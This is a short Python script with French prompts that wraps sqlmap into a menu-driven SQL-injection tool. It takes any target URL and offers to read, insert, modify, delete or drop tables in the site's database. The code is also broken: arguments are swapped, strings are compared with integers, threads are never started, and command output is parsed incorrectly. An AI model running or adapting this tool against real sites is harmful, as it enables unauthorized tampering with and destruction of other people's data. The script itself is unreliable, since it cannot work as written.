import subprocess
import threading
import re
print("****====SQLEXP=====****")

url = input("entrer le lient et le parameter (https://exemple.com/index.php?id=1) : ")

def main():
	print("choisir le level de l'exploit \n\n")
	print("1) level 1 \n")
	print("2) level 2 \n")
	print("3) level 3 \n")
	print("4) level 4 \n")
	print("5) level 5 \n\n")
	scanOption = input("choisir (1-5) : ")
	print("choisir l'evenment : \n\n")
	print("1) Lire ou base de donnes  \n")
	print("2) Inser a la base de donnes \n")
	print("3) Modifier sur la base de donnes \n")
	print("4) Supremer un champt ou des information dans la base de donnes \n")
	print("5) droper un tableux dans la base de donnes \n\n")
	eventOption = input("choisir (1-5) : ")
	start(eventOption, scanOption)
	
	
def start(scan, event):
	if scan == 1 and event == 1:
		threading.Thread(daemon=True)
		dbOut = subprocess.run(f"sqlmap -u '{url}' --dbs --batch", stdout=subprocess.PIPE,stderr=subprocess.STDOUT,text=True)
		dbname = searchInOut(dbOut, "^\*\*$")
		threading.Thread(daemon=True)
		subprocess.run(f"sqlmap -u '{url}' -D {dbname} --tables --batch")
		
		

def searchInOut(out, RegExp):
	for line in out:
		line = line.strip()	
		match = re.search(rf"{RegExp}", line)
		return match